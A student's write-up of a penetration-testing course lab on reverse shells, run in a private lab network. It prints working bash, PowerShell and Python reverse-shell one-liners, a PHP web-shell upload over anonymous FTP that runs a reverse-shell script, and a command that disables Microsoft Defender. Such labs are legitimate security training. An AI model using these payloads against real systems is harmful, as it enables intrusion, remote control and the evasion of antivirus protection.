# Lab 8.2 - Reverse Shells
* 💡A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.
* In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems

## Bash Reverse Shell on Linux
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
2. Determine your DHCP address for your kali vm's eth0 (not wg0)
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session.
* Open 2 terminal windows

```
// Terminal Window 1
ssh sarah.fornaldes@cyber@10.0.17.200
```
```
// Terminal Window 2
ip a
nc -nlvp 4449
```
```
// Terminal Window 1
/bin/bash -i >& /dev/tcp/10.0.17.106/4449 0>&1
```
<img width="1196" alt="Deliverable 0" src="https://user-images.githubusercontent.com/60114072/199280568-f99ea79b-6ab1-4dd2-959c-fd296144ee7a.png">

## Traffic Analysis of bash reverse shell
###  Deliverable 1.  Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session.  Provide a screenshot showing the followed tcp stream, similar to the screenshot below.
* Open Wireshark
  * select eth0 and capture using port 4449, start the packet capture
  * Go back to terminal window 2 (where you are listening on rocky) , in the nc session run the following command 
```
pwd
whoami
ls /
```
  * go to the filter bar and type ```tcp.stream eq 1```
  * Right click on the packet 1, select follow, select tcp stream
* Deliverable 1:
<img width="655" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/200021099-8a4233da-147e-4187-9b35-3f08287c09e5.png">

### Deliverable 2.  Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener.  You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script.  Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.
* Hints:  Remember on this, you will need to target your wg0 interface as pippen is on the target network.  Provide a screenshot showing the command launched through your shell and the caught nc connection.
* run ```ip a``` to find your inet address
<img width="573" alt="Deliverable 2a" src="https://user-images.githubusercontent.com/60114072/200026397-7761897b-5d12-4323-8bef-2b3846b97265.png">

* Try this on Pippin, open two terminal windows up again
```
// Terminal window 1
cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php sarah-backdoor5.php
echo '/bin/bash -i >& /dev/tcp/10.0.99.40/4449 0>&1' > sarah-script2.sh
ftp -i 10.0.5.25 (user=anonymous, no pass)
ftp> cd upload
ftp> put sarah-backdoor5.php
ftp> put sarah-script2.sh
ls
exit
curl 'http://10.0.5.25/upload/sarah-backdoor5.php?cmd=ls%20-l'
curl 'http://10.0.5.25/upload/sarah-backdoor5.php?cmd=chmod%20777%20sarah-script2.sh'
```
```
// Terminal window 1
nc -nlvp 4449
```
```
// Terminal window 2
curl 'http://10.0.5.25/upload/sarah-backdoor5.php?cmd=./sarah-script2.sh'  
```
```
// Terminal window 1
whoami
hostname
```
<img width="1200" alt="Deliverable 2" src="https://user-images.githubusercontent.com/60114072/200203323-0fe51078-8c7f-43b1-ae00-507a337e8a2a.png">


## Windows Powershell Reverse Shell
### References
* https://book.hacktricks.xyz/shells/shells/windows

* The following powershell code is run via cmd.exe. Changed ATTACKERIP and ATTACKERPORT to the eth0 IP on kali and port you assigned to a nc listener.
* Open win10 box, chrome remote desktop kalibox from there
* In Win10 box: Open command prompt and run the following script
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.106',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
## Microsoft Defender to the Rescue
* Microsoft Defender is an outstanding antivirus platform and it knows we are up to no good, in order to progress with the example we will need to turn off AV protection.  Figure out how to do this.  We will need to consider Microsoft Defender and other host based protections in our penetration testing efforts.
* In win10: To disable AV protection
* Open powershell as admin
```
Set-MpPreference -DisableIntrusionPreventionSystem $true -DisableIOAVProtection $true -DisableRealtimeMonitoring $true -DisableScriptScanning $true -EnableControlledFolderAccess Disabled -EnableNetworkProtection AuditMode -Force -MAPSReporting Disabled -SubmitSamplesConsent NeverSend
```
### Deliverable 3.  Access your windows system on SEC335-WAN via remmina (so that you can copy paste). Provide a screenshot similar to the one below that shows the unsuccessful execution of powershell via cmd.exe followed by the successful reverse shell after you figure out how to turn off Windows Defender.
* In Win10 box, in command prompt, re-run the powershell script
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.106',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
* In kali, re-run nc command
```
// Terminal window 1
nc -nlvp 4449
whoami
```
<img width="896" alt="Deliverable 3" src="https://user-images.githubusercontent.com/60114072/200426118-cd6abb12-e348-403b-b27e-47d6814bb14b.png">

### Deliverable 4.  Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets.  Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.
* https://highon.coffee/blog/reverse-shell-cheat-sheet/
* in kali
```
// Terminal Window 1
ssh sarah.fornaldes@cyber@10.0.17.200
```
```
// Terminal Window 2
nc -nlvp 4449
```
```
// Terminal Window 1
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.106",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
<img width="1106" alt="Deliverable 4" src="https://user-images.githubusercontent.com/60114072/200428905-03f5e04c-0152-45a5-873f-e02273cbf64e.png">

## Reflection:

This lab was pretty easy, I had a bit of a problem getting the script for deliverable 3 to work though.
